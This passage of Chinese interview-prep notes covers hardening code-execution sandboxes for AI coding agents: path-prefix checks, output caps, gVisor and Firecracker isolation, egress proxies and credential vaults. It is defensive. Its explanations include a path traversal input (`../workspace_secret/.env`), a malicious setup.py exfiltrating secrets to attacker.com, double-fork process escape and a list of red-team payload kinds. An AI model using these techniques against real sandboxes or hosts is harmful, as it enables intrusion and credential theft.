   - 代码 B（输出截断）：`out, err = await asyncio.wait_for(proc.communicate(), timeout=5); return out[:65536]`

<details>
<summary>参考思路与修复方案</summary>

- **漏洞 A（兄弟目录前缀碰撞绕过 / Sibling Prefix Collision）**：若存在同级目录 `/workspace_secret/.env`，字符串 `"/workspace_secret/.env".startswith("/workspace")` 返回 `True`，攻击者只需传入 `../workspace_secret/.env` 即可轻松越狱！
  - **精确修复**：改用路径层级语义校验 `Path(real).is_relative_to(Path(os.path.realpath("/workspace")))`（或在老版本 Python 中使用 `os.path.commonpath([root_real, real]) == root_real`），同时拒绝空字节 `\x00`。
- **漏洞 B（先全量缓存后截断导致控制面 OOM + 超时残留孤儿进程）**：`proc.communicate()` 会在内存中无限缓冲子进程的全部 stdout/stderr 直到进程退出，恶意脚本 1 秒打印 500MB 即可先一步把控制面打 OOM；此外 `wait_for` 超时仅抛出异常并未自动 `proc.kill()` 回收子进程及容器内进程组。
  - **精确修复**：使用分块异步循环 `_read_stream_capped(stream, 65536)` 边读边计数，满额立即 `proc.kill()` 截断；并在容器内用 `timeout -k 1 -s KILL` 包裹独立进程组确保超限/超时后子进程树零残留。

</details>

6. **【内核安全边界演进】既然我们给 Docker 配齐了 `--user 65534:65534`、`--cap-drop=ALL`、`--read-only`、`no-new-privileges` 和定制 Seccomp-BPF，为什么公有云多租户 Agent 平台（如 E2B、Modal）依然不敢直接用标准 `runc` 容器跑不可信代码？**

<details>
<summary>参考思路与关键要点</summary>

- **共享宿主机 Linux 内核的物理上限**：标准 `runc` 容器本质上仍是宿主机内核上受 Namespaces 和 cgroups 约束的进程，即使严苛 Seccomp 仍需放行数十到上百个核心系统调用（如 `mmap`、`futex`、`openat`、`socket`、`fcntl`）。一旦宿主机 Linux 内核在这些高频基础路径爆出内存破坏或提权 0-day（类似 Dirty Pipe、Dirty COW），恶意代码可击穿容器边界直达内核 Ring 0，跨租户窃取整台宿主机上所有其他用户的内存与凭据。
- **架构升级路径**：公有云多租户不可信执行必须再叠一层硬隔离边界——无 `/dev/kvm` 环境切 **gVisor `runsc`**（用户态 Go 内核 Sentry 截获系统调用），有 `/dev/kvm` 裸金属环境切 **Firecracker MicroVM**（KVM 硬件虚拟化 + 每租户独立极简 Guest 内核 + Jailer，详见下一节 [microvm-warmpool](/notes/02-agent-infra-advanced/microvm-warmpool/)）。

</details>

7. **【大厂 Staff 级连环追问链】主问：你负责为一家支持 200 QPS 峰值的企业级 Coding Agent 平台设计代码执行沙箱引擎。业务要求：① Agent 必须能执行任意 `pytest` / `npm test`、② 能安装公网 PyPI/npm 包并拉取企业私有 GitHub 仓库、③ 严禁任何租户或间接注入窃取企业 `GITHUB_TOKEN` 与宿主机凭据、④ 具备全自动红队 CI 门禁。请给出端到端架构设计。**

<details>
<summary>完整 Staff 级主答 + 3 轮递进深挖追问</summary>

- **主问四层架构设计**：
  1. **控制面 / 执行面物理隔离**：Orchestrator 运行在独立控制面集群，持有调度权与审计日志；执行面集群与核心内网隔离，每个 Agent Session 分配独立加固沙箱（单租户私有云用 Hardened `runc` + 定制 Seccomp，多租户公有云升格至 Firecracker MicroVM / gVisor），容器内零业务密钥、UID `65534`、`--cap-drop=ALL`、`no-new-privileges`、`--read-only` + 受限 `tmpfs`、`--memory == --memory-swap`、`--pids-limit`、`--log-driver=none`。
  2. **双网出网治理与 Credential Vault**：沙箱仅接入无公网路由的 `--internal` 网络，经由边界 Envoy/自研 Egress Proxy 出网；代理层做域名白名单（仅放行内部 PyPI/npm 镜像仓库与 `github.com`）+ 单次 DNS 解析 IP 钉扎（封死 RFC1918、`169.254.0.0/16` 与 IPv6 私有段），并按会话级最小权限动态注入短效 GitHub App Installation Token。
  3. **有状态会话执行器与反杀保护**：容器内运行轻量 `execd` 或受控进程组执行包装器，所有输出通过增量流式 64 KiB 字节上限回传控制面；双保险超时强杀 + 超时标脏自动重建 + 双 TTL（Idle 5m / Max 30m）Reaper 与启动孤儿清扫。
  4. **红队 CI 门禁与可观测性**：每次镜像/策略变更自动跑 7 类红队载荷（Fork Bomb、OOM 137、CPU 超时、500MB stdout 轰炸、RootFS 写入、IMDS/RFC1918 SSRF、符号链接穿越），全部 100% 拦截且无宿主机 Swap/RSS 异常才允许发布；全链路指标接入 OpenTelemetry（见 [otel-tracing](/notes/02-agent-infra-advanced/otel-tracing/)）。

- **追问 1：在 `pip install` 与 `git clone` 场景中，如果攻击者在第三方包的 `setup.py` 里写了恶意代码，在 `pip install` 期间尝试把私有仓库代码或环境变量外发到外部域名，你的 Credential Vault 和 Egress Proxy 如何联手拦住？**
  - **要点**：第一，私有仓库凭证仅存在边界代理的 Credential Vault，沙箱内 `env` 根本没有真实 `GITHUB_TOKEN`，`setup.py` 偷不到任何密钥；第二，Egress Proxy 强制域名白名单——如果企图往 `attacker.com` 外发，代理直接 `403` 拦截；第三，更深一层防御“借白名单通道外泄”（例如通过 `git push` 或往公开 GitHub Gist 写入）：代理不仅校验域名，还校验**HTTP 方法 + 精确仓库路径前缀**（仅允许向当前任务授权的 `org/repo-X` 发起只读 `git-upload-pack`，拒绝 `git-receive-pack` 与其他仓库/Gist 路径），彻底掐断白名单绕过外泄！

- **追问 2：如果 `setup.py` 或用户测试脚本故意通过双 `fork`（`daemonize`）脱离当前进程组，在后台常驻跑挖矿循环，或者在 `/tmp` 写满海量稀疏文件，你的单次 `exec_cmd` 超时机制怎么确保不会遗漏僵尸进程或打爆空间？**
  - **要点**：进程组 `killpg(-pgid, SIGKILL)` 只能杀同一进程组内的任务，双 `fork` + `setsid()` 确实能逃出单次 `exec` 的 PGID！生产级根治靠三道铁锁：① **超时标脏整容器销毁 / `cgroup.kill`**：在 Linux 5.14+ cgroups v2 下，往容器专属 cgroup 的 `cgroup.kill` 写入 `1` 会由内核原子杀死该 cgroup 树下**所有进程（无论脱离了多少次 `setsid`！）**；若需彻底清零残留文件与状态，发生超时直接标脏并销毁整个沙箱容器；② **空间与文件封顶**：`/tmp` 挂载受 `size=64m` 与容器 `memory.max` 双重封顶，且 `--ulimit fsize=33554432` 限制单文件最大 32MB，稀疏文件逻辑偏移量超限立刻收到 `SIGXFSZ` / `-EFBIG`，物理占用触顶立刻触发 `ENOSPC` / OOM！

- **追问 3：凌晨两点安全应急响应通告爆出一个影响当前宿主机 Linux 内核的高危 `io_uring` 容器逃逸 0-day，而你的 200 QPS 集群当前正跑在标准 Docker `runc` 上，还没来得及升内核，你如何在 10 分钟内止血，以及中期如何零停机演进隔离架构？**
  - **要点**：① **10 分钟应急止血（热切 Seccomp + 内核开关）**：在宿主机立即通过 sysctl 执行 `sysctl -w kernel.io_uring_disabled=2`（Linux 6.3+ 全局禁用非特权 `io_uring`），同步推送更新版 Seccomp-BPF Profile 显式封死 `io_uring_setup`/`io_uring_enter`/`io_uring_register` 返回 `EPERM`，滚动重建新建沙箱（分钟级全覆盖，零业务代码改动）；② **中期零停机演进**：借助抽象的 `SandboxBackend` 接口（类似 OpenSandbox），按灰度流量比例将不可信租户平滑切流至 **gVisor `runsc`**（无需换机器，普通节点即切）或新扩容的裸金属 **Firecracker MicroVM + Snapshot 暖池**，同时保留 `runc` 仅服务内部低风险任务，在不中断 200 QPS 业务的前提下完成隔离层级升维！

</details>
